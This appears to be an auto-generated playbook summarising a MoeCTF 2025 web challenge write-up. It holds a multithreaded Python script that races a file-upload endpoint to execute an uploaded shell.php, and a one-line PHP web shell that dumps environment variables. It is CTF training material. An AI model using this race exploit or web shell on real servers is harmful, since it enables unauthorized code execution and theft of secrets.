# 第十五章

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-14D512C46CFA6B5D`
> Repository: XDSEC/MoeCTF_2025
> Original path: writeups/lo4pca/Web/第十五章.md
> Source: https://github.com/XDSEC/MoeCTF_2025/blob/da9e708029f4666da270064c5776ddd29c61dd6f/writeups/lo4pca/Web/第十五章.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** MoeCTF 2025
**Difficulty:** 

## Description

Public moectf 2025 write-up for 第十五章.

## Concept

Reproduce the documented solution for 第十五章 and recover the flag.

## Objective

Reproduce the documented solution for 第十五章 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3

## Tools

file

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```py
import requests
import concurrent.futures
import threading
URL=""
def request(stop_event):
    url = f"{URL}upload.php"
    files = {'upload_file': open('shell.php', 'rb')}
    data = {'submit': '上传'}
    requests.post(url=url, data=data, files=files)
    r=requests.get(f'{URL}uploads/shell.php')
    if r.status_code == 200:
        print('OK')
        print(r.text)
        stop_event.set()
def main():
    num_requests = 800
    max_threads = 80
    stop_event = threading.Event()
    with concurrent.futures.ThreadPoolExecutor(max_threads) as executor:
        for _ in range(num_requests):
            if not stop_event.is_set():
                executor.submit(request, stop_event)
            else:
                break
    print("Program stopped")
if __name__ == "__main__":
    main()
```

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

```php
<?=`env`;
```

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

Documented artifact:
Unknown: Failed to open stream: No such file or directory in Unknown on line 0

## Source

- Repository: `XDSEC/MoeCTF_2025`
- Path: `writeups/lo4pca/Web/第十五章.md`
- Commit: `da9e708029f4666da270064c5776ddd29c61dd6f`
- URL: https://github.com/XDSEC/MoeCTF_2025/blob/da9e708029f4666da270064c5776ddd29c61dd6f/writeups/lo4pca/Web/第十五章.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
